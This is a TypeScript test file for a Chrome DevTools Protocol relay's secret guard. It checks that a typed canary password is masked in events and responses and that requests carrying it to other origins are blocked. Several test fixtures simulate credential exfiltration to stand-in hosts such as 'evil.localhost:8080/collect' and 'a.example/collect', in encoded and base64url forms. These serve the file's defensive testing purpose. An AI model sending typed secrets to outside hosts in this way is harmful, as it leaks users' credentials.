// type_secret's part of the model (C11, type_secret, rules 4 and 9): the tab that a client's press reaches while the
// service's click runs, the watch of a typed value (the merge guard's Fetch for every request of the tab, then the
// hiding in each answer and event to a client) until the tab closes. Real CDP clients on the relay's socket, the fake
// receiver behind its bridge. Every value here is a TEST value.

import { test } from "node:test";
import assert from "node:assert/strict";
import type { CDPConnection } from "../src/cdp.ts";
import { GUARD_TEXT, WATCH_PATTERN } from "../src/relay/merge-guard.ts";
import type { SecretWatch } from "../src/relay/secret-hide.ts";
import { hideFormBytes, hideForms, SECRET_MASK, typeGuardDecision } from "../src/service/signins/act-rules.ts";
import { harness, until, type Harness } from "./fake-bridge.ts";

const ORIGIN = "http://login.localhost:8080";
const VALUE = "Canary-Relay-Typed-9Wq";
const FORMS = [VALUE, encodeURIComponent(VALUE), JSON.stringify(VALUE).slice(1, -1), Buffer.from(VALUE).toString("base64").replace(/=+$/, ""), Buffer.from(VALUE).toString("base64url")];
const holds = (x: unknown) => { const t = JSON.stringify(x); return FORMS.some((f) => t.includes(f)) || t.includes(Buffer.from(VALUE).toString("base64")); };

/** The service's watch of VALUE as type_secret builds it (type-secret.ts): the act's five forms and its guard. */
const watchOf = (value = VALUE, field: "username" | "password" = "password"): SecretWatch => ({
  hide: (t) => hideForms(t, value),
  hideBytes: (b) => hideFormBytes(b, value),
  stops: (req) => typeGuardDecision({ ...(req as object), url: String(req?.url ?? "") } as never, [ORIGIN], value, field) === "fail",
});

/** A tab of the connection's own, with auto-attach on. */
async function page(h: Harness, c: CDPConnection) {
  await c.send("Target.setAutoAttach", { autoAttach: true, waitForDebuggerOnStart: false, flatten: true });
  const attached = c.waitForEvent("Target.attachedToTarget");
  const { targetId } = await c.send("Target.createTarget", { url: "about:blank" });
  const ev = await attached;
  return { targetId, sessionId: ev.sessionId as string, tab: [...h.fake.tabs.values()].find((t) => t.targetId === targetId)! };
}
const cdp = (h: Harness, tabId: number, method: string, params: object, sessionId?: string) => h.fake.emit("debugger.onEvent", { source: sessionId ? { tabId, sessionId } : { tabId }, method, params });

test("the press of the service's click: the model keeps each tab where a client of the scope presses while the watch runs; a move, another scope's press and a press after the stop do not count", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1"), d = await h.connect("s2");
    const a = await page(h, c), b = await page(h, d);
    const port = h.relay.model.typePort();
    const stop = port.watchPresses("s1");
    const press = (x: CDPConnection, sid: string, type: string) => x.send("Input.dispatchMouseEvent", { type, x: 10, y: 10, button: "left", clickCount: 1 }, sid);
    await press(c, a.sessionId, "mouseMoved");
    await press(d, b.sessionId, "mousePressed");
    assert.deepEqual(stop(), [], "a move and another scope's press");
    const again = port.watchPresses("s1");
    await press(c, a.sessionId, "mousePressed");
    await press(c, a.sessionId, "mouseReleased");
    assert.deepEqual(again(), [a.tab.id]);
    await press(c, a.sessionId, "mousePressed");
    assert.deepEqual(again(), [a.tab.id], "the stop keeps its tabs; no press after it counts");
    assert.equal(port.tabScope(a.tab.id), "s1");
    assert.equal(port.tabScope(b.tab.id), "s2");
    assert.equal(port.tabScope(9999), null);
  } finally { await h.close(); }
});

test("the watch: the guard's Fetch first, with WATCH_PATTERN beside the guard's patterns and the client's; the hiding in each answer and event to every client until the tab closes; ids and methods stay", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*.png" }], handleAuthRequests: true }, a.sessionId);
    const port = h.relay.model.typePort();
    const before = h.fake.sent("debugger.sendCommand", "Fetch.enable").length;
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    const enable = h.fake.sent("debugger.sendCommand", "Fetch.enable").slice(before);
    assert.deepEqual(enable.map((r) => r.args), [[{ tabId: a.tab.id }, "Fetch.enable", { patterns: [...h.relay.model.guard.patterns, WATCH_PATTERN, { urlPattern: "*.png" }], handleAuthRequests: true }]], "the guard's, the watch's and the client's patterns, and its auth");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), true);
    // A client's later Fetch.enable keeps the watch's pattern.
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*.css" }] }, a.sessionId);
    assert.deepEqual(h.fake.sent("debugger.sendCommand", "Fetch.enable").at(-1)!.args[2].patterns, [...h.relay.model.guard.patterns, WATCH_PATTERN, { urlPattern: "*.css" }]);
    // Events of both tabs: a console line, a DOM attribute, a network event with the value URL-encoded in its body.
    const got: any[] = [];
    for (const m of ["Runtime.consoleAPICalled", "DOM.attributeModified", "Network.requestWillBeSent"]) c.on(m, (p) => got.push({ m, p }));
    await c.send("Runtime.enable", {}, a.sessionId).catch(() => {});
    cdp(h, a.tab.id, "Runtime.consoleAPICalled", { type: "log", executionContextId: 3, args: [{ type: "string", value: `the value is ${VALUE}` }] });
    cdp(h, b.tab.id, "DOM.attributeModified", { nodeId: 4, name: "value", value: VALUE });
    cdp(h, a.tab.id, "Network.requestWillBeSent", { requestId: "r1", loaderId: "L", request: { url: `${ORIGIN}/login`, method: "POST", postData: `user=x&p=${encodeURIComponent(VALUE)}` } });
    await until(() => got.length === 3, "the three events");
    assert.ok(!got.some((g) => holds(g.p)), JSON.stringify(got));
    assert.equal(got.find((g) => g.m === "Runtime.consoleAPICalled").p.args[0].value, `the value is ${SECRET_MASK}`);
    assert.equal(got.find((g) => g.m === "DOM.attributeModified").p.value, SECRET_MASK, "another tab of the client: every client message");
    assert.equal(got.find((g) => g.m === "Network.requestWillBeSent").p.request.postData, `user=x&p=${SECRET_MASK}`);
    assert.equal(got.find((g) => g.m === "Network.requestWillBeSent").p.requestId, "r1", "ids stay");
    // Answers: a script's result, and a body in base64 whose bytes keep their length.
    const body = Buffer.from(`{"token":"${VALUE}","n":1}`);
    h.fake.command = (_t, method) => method === "Runtime.evaluate" ? { result: { type: "string", value: `<input value="${VALUE}">` } }
      : method === "Network.getResponseBody" ? { body: body.toString("base64"), base64Encoded: true } : undefined;
    const ev = await c.send("Runtime.evaluate", { expression: "document.body.innerHTML" }, a.sessionId);
    assert.equal(ev.result.value, `<input value="${SECRET_MASK}">`);
    const rb = await c.send("Network.getResponseBody", { requestId: "r1" }, a.sessionId);
    const back = Buffer.from(rb.body, "base64");
    assert.equal(back.length, body.length, "the same length");
    assert.equal(back.toString(), `{"token":"${"*".repeat(VALUE.length)}","n":1}`);
    // The tab closes: the hiding of its value ends with it.
    h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the watch's end");
    const later: any[] = [];
    c.on("DOM.attributeModified", (p) => later.push(p));
    cdp(h, b.tab.id, "DOM.attributeModified", { nodeId: 5, name: "value", value: VALUE });
    await until(() => later.length === 1, "the event");
    assert.equal(later[0].value, VALUE, "no watch after the tab closed");
  } finally { await h.close(); }
});

test("the guard: a paused request that carries the value to another origin fails and no client gets it; one to the record's origin goes on; a request with no value goes to the client that asked for it", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, a.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const paused = (requestId: string, url: string, postData?: string) => cdp(h, a.tab.id, "Fetch.requestPaused", { requestId, request: { url, method: postData === undefined ? "GET" : "POST", headers: {}, ...(postData === undefined ? {} : { postData }) }, resourceType: "XHR", frameId: "F" });
    const answerOf = (id: string) => h.fake.requests.find((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id);
    paused("x1", "http://evil.localhost:8080/collect", `p=${encodeURIComponent(VALUE)}`);
    paused("x2", `http://evil.localhost:8080/?q=${Buffer.from(VALUE).toString("base64url")}`);
    paused("x3", `${ORIGIN}/login`, `p=${encodeURIComponent(VALUE)}`);
    paused("x4", "http://evil.localhost:8080/ok", "nothing secret");
    await until(() => answerOf("x1") && answerOf("x2") && seen.includes("x3") && seen.includes("x4"), "the guard's answers and the client's pauses");
    for (const id of ["x1", "x2"]) assert.deepEqual(answerOf(id)!.args.slice(1), ["Fetch.failRequest", { requestId: id, errorReason: "BlockedByClient" }], id);
    assert.ok(!seen.includes("x1") && !seen.includes("x2"), "no client gets a request that the guard failed");
    assert.equal(h.relay.model.guard.state().counts.secretStops, 2);
    assert.ok(h.logs.some((l) => l === "merge guard: type_secret's guard failed a request of tab 7 that carried a typed value; failed so far: 1"), h.logs.join("\n"));
    assert.ok(!h.logs.some((l) => l.includes("evil.localhost") || holds(l)), "no host and no value in a log line");
    // A client that did not ask for a pause: the watch's own pause goes on.
    await c.send("Fetch.disable", {}, a.sessionId);
    paused("x5", "http://evil.localhost:8080/plain");
    await until(() => answerOf("x5"), "the continue");
    assert.equal(answerOf("x5")!.args[1], "Fetch.continueRequest");
    assert.deepEqual(h.fake.sent("debugger.sendCommand", "Fetch.enable").at(-1)!.args[2].patterns, [...h.relay.model.guard.patterns, WATCH_PATTERN], "the client's Fetch.disable keeps the watch's pattern");
    // A paused request too large for the link fails in a watched tab.
    h.fake.emit("bridge.tooLarge", { of: "debugger.onEvent", method: "Fetch.requestPaused", tabId: a.tab.id, requestId: "x6" });
    await until(() => answerOf("x6"), "the fail of a request too large");
    assert.equal(answerOf("x6")!.args[1], "Fetch.failRequest");
  } finally { await h.close(); }
});

test("the watch follows the page to the added tab of tabs.onReplaced; a tab that is not armed (no client session) gets no watch", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(9999, watchOf()), false, "no such tab");
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    const added = h.fake.replace(a.tab);
    await until(() => h.relay.model.guard.isWatched(added.id), "the watch on the added tab");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), false);
    // A tab with no client session is not armed: no watch, so nothing is typed there.
    const d = await h.connect("s1");
    const b = await page(h, d);
    await d.close();
    await until(() => !h.relay.model.guard.isArmed(b.tab.id), "the detach");
    assert.equal(await port.watchSecret(b.tab.id, watchOf()), false, "not armed: no watch, nothing typed");
  } finally { await h.close(); }
});

test("the hiding skips only the protocol's own fields outside page data: a header named X-User-Id and a script's object {id} are hidden; a requestId of the protocol stays", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const got: any[] = [];
    c.on("Network.requestWillBeSent", (p) => got.push(p));
    cdp(h, a.tab.id, "Network.requestWillBeSent", { requestId: VALUE, loaderId: "L", request: { url: `${ORIGIN}/x`, method: "GET", headers: { "X-User-Id": VALUE, id: VALUE } } });
    await until(() => got.length === 1, "the event");
    assert.deepEqual(got[0].request.headers, { "X-User-Id": SECRET_MASK, id: SECRET_MASK }, "page data under id-like keys");
    assert.equal(got[0].requestId, VALUE, "the protocol's own requestId (Chrome makes it) stays");
    h.fake.command = (_t, method) => method === "Runtime.callFunctionOn" ? { result: { type: "object", value: { id: VALUE, nodeId: VALUE, list: [{ requestId: VALUE }] } } } : undefined;
    const r = await c.send("Runtime.callFunctionOn", { functionDeclaration: "function () { return this; }", objectId: "1.2.3", returnByValue: true }, a.sessionId);
    assert.deepEqual(r.result.value, { id: SECRET_MASK, nodeId: SECRET_MASK, list: [{ requestId: SECRET_MASK }] }, "a script's value: every string");
  } finally { await h.close(); }
});

test("the guard refuses a client's Fetch.continueRequest with a new url in a watched tab, and the request fails; in an unwatched tab it goes as before", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    for (const t of [a, b]) await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, t.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "u1", request: { url: `${ORIGIN}/login`, method: "POST", headers: {}, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    cdp(h, b.tab.id, "Fetch.requestPaused", { requestId: "u2", request: { url: `${ORIGIN}/login`, method: "POST", headers: {}, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    await until(() => seen.includes("u1") && seen.includes("u2"), "both pauses at the client");
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "u1", url: "http://a.example/collect" }, a.sessionId)), GUARD_TEXT.watchedUrl);
    await until(() => h.fake.requests.some((r) => r.args?.[1] === "Fetch.failRequest" && r.args[2]?.requestId === "u1"), "the fail");
    assert.ok(!h.fake.requests.some((r) => r.args?.[1] === "Fetch.continueRequest" && r.args[2]?.requestId === "u1"), "no continue to the new url");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "u2", url: "http://a.example/collect" }, b.sessionId)), "no error", "an unwatched tab: as before");
  } finally { await h.close(); }
});

test("a popup of a watched tab gets the watch before its first request (its guard's Fetch has the watch's pattern at the arm); a popup that no client takes closes", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const popup = h.fake.newTab("about:blank", a.tab);
    await until(() => h.relay.model.guard.isArmed(popup.id), "the popup's arm");
    const arm = h.fake.sent("debugger.sendCommand", "Fetch.enable").find((r) => r.args[0].tabId === popup.id && !r.args[0].sessionId)!;
    assert.deepEqual(arm.args[2].patterns, [...h.relay.model.guard.patterns, WATCH_PATTERN], "the arm's first Fetch.enable");
    assert.equal(h.relay.model.guard.isWatched(popup.id), true);
    cdp(h, popup.id, "Fetch.requestPaused", { requestId: "p1", request: { url: "http://evil.localhost:8080/c", method: "POST", headers: {}, postData: VALUE }, resourceType: "XHR", frameId: "F" });
    await until(() => h.fake.requests.some((r) => r.args?.[1] === "Fetch.failRequest" && r.args[2]?.requestId === "p1"), "the popup's guard");
    // A client with no auto-attach: nobody takes the next popup, so it would run with no guard: it closes.
    await c.send("Target.setAutoAttach", { autoAttach: false, waitForDebuggerOnStart: false, flatten: true });
    const lone = h.fake.newTab("about:blank", a.tab);
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === lone.id), "the close of the popup that no client took");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${lone.id} closes: no client holds it`), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a watched tab closes when its last client leaves or Chrome detaches it; its value stays hidden until its tabs.onRemoved", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    // Chrome detaches tab b (the debugging infobar's Cancel): no guard there now.
    h.fake.emit("debugger.onDetach", { source: { tabId: b.tab.id }, reason: "canceled_by_user" });
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === b.tab.id), "the close at Chrome's detach");
    await c.close();
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the close at the last client's leave");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: no client holds it`), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${b.tab.id} closes: Chrome detached it`), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("after a link loss: a watched tab of the receiver's map with the same target closes; a tab id that names another target (a new Chrome) loses the old watch and stays open", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.tabs.get(b.tab.id)!.targetId = "T-new-chrome";
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the close of the same tab");
    assert.ok(!h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === b.tab.id), "the other target stays open");
    assert.equal(h.relay.model.guard.isWatched(b.tab.id), false, "its old watch went");
    // The hiding of b's old value went with it: a new client's tab gets the text as it is.
    const d = await h.connect("s1");
    const e = await page(h, d);
    const got: any[] = [];
    d.on("DOM.attributeModified", (p) => got.push(p));
    cdp(h, e.tab.id, "DOM.attributeModified", { nodeId: 1, name: "value", value: "Canary-Second-Typed-4Zp" });
    await until(() => got.length === 1, "the event");
    assert.equal(got[0].value, "Canary-Second-Typed-4Zp");
  } finally { await h.close(); }
});
